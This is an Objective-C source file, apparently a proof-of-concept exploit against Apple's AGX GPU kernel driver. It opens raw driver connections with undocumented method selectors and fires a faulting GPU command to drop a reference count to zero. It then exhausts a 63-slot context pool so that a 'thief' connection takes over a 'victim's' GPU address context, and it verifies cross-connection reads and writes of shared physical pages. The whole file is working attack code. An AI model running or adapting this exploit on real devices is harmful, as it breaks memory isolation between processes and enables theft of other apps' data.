#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <time.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <mach/vm_region.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static double nowSec(void) {
    struct timeval tv; gettimeofday(&tv, NULL);
    return (double)tv.tv_sec + (double)tv.tv_usec / 1e6;
}

static uint64_t rwRegionLen(const void* p) {
    uint64_t cur = (uint64_t)p, total = 0;
    for (int i = 0; i < 64; i++) {
        vm_address_t a = cur; vm_size_t sz = 0;
        vm_region_basic_info_data_64_t info; mach_msg_type_number_t c = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t port;
        if (vm_region_64(mach_task_self(), &a, &sz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &c, &port) != KERN_SUCCESS) break;
        if (a != cur || !(info.protection & VM_PROT_READ) || !(info.protection & VM_PROT_WRITE)) break;
        total += sz; cur += sz;
    }
    return total;
}

// Create a raw connection with queue + 2 shared buffers + 1 data resource.
// Returns connection handle; fills qid, ridA/B, vaA/B, ownVA/CPU/Rid.
struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
    uint64_t ownVA, ownCPU;
    uint32_t ownRid;
    uint64_t ownSize;
};

static int openRaw(io_service_t svc, RawConn* rc, uint64_t ownSize) {
    memset(rc, 0, sizeof(*rc));
    rc->ownSize = ownSize;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &rc->c);
    if (kr != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    // sel 8: data resource
    uint8_t rIn[0x68] = {0};
    const uint8_t baseBytes[] = {0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn, baseBytes, sizeof(baseBytes));
    *(uint64_t*)(rIn + 0x38) = ownSize; *(uint64_t*)(rIn + 0x40) = ownSize; *(uint64_t*)(rIn + 0x48) = ownSize;
    uint8_t rOut[0x200] = {0}; size_t rOutSz = 0x200;
    kern_return_t kr8 = IOConnectCallMethod(rc->c, 8, NULL, 0, rIn, 0x68, NULL, NULL, rOut, &rOutSz);
    if (kr8 != KERN_SUCCESS) return -2;
    rc->ownVA = *(uint64_t*)rOut; rc->ownCPU = *(uint64_t*)(rOut + 0x08);
    rc->ownRid = *(uint32_t*)(rOut + 0x24);
    return 0;
}

// Submit compA block on this connection (triggers GPU fault -> refcount drops to 0).
static uint64_t submitCompA(RawConn* rc, const uint8_t* compA) {
    memset((void*)rc->vaA, 0, 0x4000);
    memset((void*)rc->vaB, 0, 0x1000);
    memcpy((void*)rc->vaA, compA, 0x404);
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8) = 1; *(uint32_t*)(b + 12) = 0x80000000;
    *(uint32_t*)(b + 0x18) = 0xac; *(uint32_t*)(b + 0x1c) = 0x404;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}

static void runExperiment() {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf = fopen([[docs stringByAppendingPathComponent:@"steal_verify.log"] UTF8String], "w");
    NSBundle* mb = [NSBundle mainBundle];
    NSData* dA = [NSData dataWithContentsOfFile:[mb pathForResource:@"compA" ofType:@"bin"]];
    const uint8_t* pA = (const uint8_t*)dA.bytes;
    logline("STEAL_VERIFY begin wall=%.6f compA_len=%lu\n", nowSec(), (unsigned long)dA.length);

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));

    // Phase 1: Create victim connection (idx 0) with a data resource containing a marker.
    RawConn victim;
    uint64_t victimSize = 0x100000; // 1MB
    int vr = openRaw(svc, &victim, victimSize);
    logline("VICTIM open=%d conn=%#x qid=%llu ownVA=%#llx ownCPU=%#llx ownRid=%u\n",
            vr, victim.c, (unsigned long long)victim.qid,
            (unsigned long long)victim.ownVA, (unsigned long long)victim.ownCPU, victim.ownRid);
    if (vr != 0) { logline("VICTIM open failed, abort\n"); fclose(lf); _exit(1); }

    // Write marker pattern into victim's buffer at offset 0x1000.
    uint64_t cpuMapped = rwRegionLen((void*)victim.ownCPU);
    logline("VICTIM cpuMapped=%llu\n", (unsigned long long)cpuMapped);
    uint64_t markerOff = 0x1000;
    if (markerOff + 256 <= cpuMapped) {
        uint32_t* mp = (uint32_t*)(victim.ownCPU + markerOff);
        for (int i = 0; i < 64; i++) mp[i] = 0xDEAD0000 | i;
        logline("VICTIM marker written at ownCPU+%#llx: %08x %08x %08x %08x\n",
                markerOff, mp[0], mp[1], mp[2], mp[3]);
    }

    // Submit compA on victim to allocate its GART context (ctx 1).
    uint64_t vs = submitCompA(&victim, pA);
    logline("VICTIM submit status=%llu wall=%.6f\n", (unsigned long long)vs, nowSec());
    usleep(200 * 1000); // let GPU fault/restart settle

    // Phase 2: Create 62 more connections (idx 1..62), each submitting compA once.
    // Total 63 connections exhaust the 63-slot free_stack.
    static RawConn conns[64];
    conns[0] = victim;
    for (int i = 1; i < 63; i++) {
        int r = openRaw(svc, &conns[i], 0x10000); // 64KB each
        if (r != 0) { logline("conn %d open fail %d\n", i, r); break; }
        uint64_t s = submitCompA(&conns[i], pA);
        logline("conn %d status=%llu wall=%.6f\n", i, (unsigned long long)s, nowSec());
        usleep(70 * 1000);
    }
    logline("PHASE2 done: 63 connections submitted wall=%.6f\n", nowSec());
    usleep(500 * 1000); // let all restarts settle

    // Phase 3: Create the 64th connection (thief). Its pool_alloc should steal ctx 1 (victim).
    RawConn thief;
    uint64_t thiefSize = 0x100000; // 1MB
    int tr = openRaw(svc, &thief, thiefSize);
    logline("THIEF open=%d conn=%#x qid=%llu ownVA=%#llx ownCPU=%#llx ownRid=%u\n",
            tr, thief.c, (unsigned long long)thief.qid,
            (unsigned long long)thief.ownVA, (unsigned long long)thief.ownCPU, thief.ownRid);
    if (tr != 0) { logline("THIEF open failed, abort\n"); fclose(lf); _exit(1); }

    // Submit compA on thief to trigger pool_alloc -> steal.
    uint64_t ts = submitCompA(&thief, pA);
    logline("THIEF submit status=%llu wall=%.6f\n", (unsigned long long)ts, nowSec());
    usleep(500 * 1000); // let steal + restart settle

    // Phase 4: Check if thief's GART now maps victim's physical pages.
    // The victim's marker is at victim.ownVA + 0x1000.
    // If steal worked, thief's GART context (now ctx 1) maps the same physical pages.
    // Try reading victim's marker VA through thief's CPU mapping.
    // 
    // Actually, the steal gives thief the victim's CONTEXT ID, not the victim's VA mapping.
    // The thief's own VA range (ownVA) is mapped through the stolen context.
    // The victim's VA range (victim.ownVA) is also mapped through the same context.
    // So if both ownVA == 0x10000000000, they share the same GART mapping.
    // 
    // Check: does thief's ownCPU + markerOff contain the victim's marker?
    uint64_t thiefMapped = rwRegionLen((void*)thief.ownCPU);
    logline("THIEF cpuMapped=%llu ownVA=%#llx victimVA=%#llx\n",
            (unsigned long long)thiefMapped, (unsigned long long)thief.ownVA, (unsigned long long)victim.ownVA);

    if (markerOff + 256 <= thiefMapped) {
        uint32_t* tp = (uint32_t*)(thief.ownCPU + markerOff);
        logline("THIEF read at ownCPU+%#llx: %08x %08x %08x %08x\n",
                markerOff, tp[0], tp[1], tp[2], tp[3]);
        int match = (tp[0] == 0xDEAD0000 && tp[1] == 0xDEAD0001);
        logline("THIEF marker match=%d (expect DEAD0000 DEAD0001 if steal worked)\n", match);
    }

    // Also check victim's buffer is still intact (CPU side).
    if (markerOff + 256 <= cpuMapped) {
        uint32_t* vp = (uint32_t*)(victim.ownCPU + markerOff);
        logline("VICTIM re-read at ownCPU+%#llx: %08x %08x %08x %08x\n",
                markerOff, vp[0], vp[1], vp[2], vp[3]);
    }

    // Phase 5: Try writing through thief and reading through victim.
    if (markerOff + 256 <= thiefMapped && markerOff + 256 <= cpuMapped) {
        uint32_t* tp = (uint32_t*)(thief.ownCPU + markerOff + 0x100);
        tp[0] = 0xBEEF0000; tp[1] = 0xBEEF0001;
        usleep(100 * 1000);
        uint32_t* vp = (uint32_t*)(victim.ownCPU + markerOff + 0x100);
        logline("CROSS-WRITE thief wrote BEEF0000 at +%#llx, victim reads: %08x %08x\n",
                markerOff + 0x100, vp[0], vp[1]);
        int crossMatch = (vp[0] == 0xBEEF0000 && vp[1] == 0xBEEF0001);
        logline("CROSS-WRITE match=%d (if 1, thief and victim share physical pages!)\n", crossMatch);
    }

    logline("STEAL_VERIFY done wall=%.6f\n", nowSec());
    fclose(lf); lf = NULL;
    _exit(0);
}

int main() {
    @autoreleasepool {
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            runExperiment();
        });
        CFRunLoopRun();
        return 0;
    }
}
